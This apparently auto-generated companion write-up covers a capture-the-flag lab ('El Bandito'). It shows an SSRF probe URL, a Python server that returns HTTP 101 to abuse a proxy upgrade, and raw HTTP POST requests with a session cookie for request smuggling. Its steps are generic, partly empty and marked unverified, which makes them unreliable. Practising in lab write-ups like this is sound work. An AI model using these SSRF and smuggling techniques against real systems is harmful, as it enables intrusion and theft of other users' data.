# El Bandito writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9251FD428530C1E7`
> Repository: local/ingest-medium-433160e4c4
> Original path: /tmp/opencode/ingest_medium/wayback_elbandito2.html
> Source: 
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for El Bandito writeup.

## Concept

Reproduce the documented solution for El Bandito writeup and recover the flag.

## Objective

Reproduce the documented solution for El Bandito writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

nmap, gobuster, burpsuite, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** /isOnline?url=http://:80

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import sys
from http.server import HTTPServer, BaseHTTPRequestHandler
if len(sys.argv)-1 != 1:
    print("""
Usage: {} 
    """.format(sys.argv[0]))
    sys.exit()
class Redirect(BaseHTTPRequestHandler):
   def do_GET(self):
       self.protocol_version = "HTTP/1.1"
       self.send_response(101)
       self.end_headers()
HTTPServer(("", int(sys.argv[1])), Redirect).serve_forever()
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
POST /save HTTP/2
Host: {target_ip}:80
Cookie: session=eyJ1c2VybmFtZSI6ImhBY2tMSUVOIn0.aMMhBg.rfP3Iv0V-dhtpPm5ZQzReow5IcE
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Content-Length: 0
POST /send_message HTTP/1.1
Host: {target_ip}:80
Cookie: session=eyJ1c2VybmFtZSI6ImhBY2tMSUVOIn0.aMMhBg.rfP3Iv0V-dhtpPm5ZQzReow5IcE
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 900
data=

## Source

- Repository: `local/ingest-medium-433160e4c4`
- Path: `/tmp/opencode/ingest_medium/wayback_elbandito2.html`
- Commit: ``
- URL: 
- Source: https://medium.com/@0xH1S/el-bandito-writeup-tryhackme-a071cfb0fb2a

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
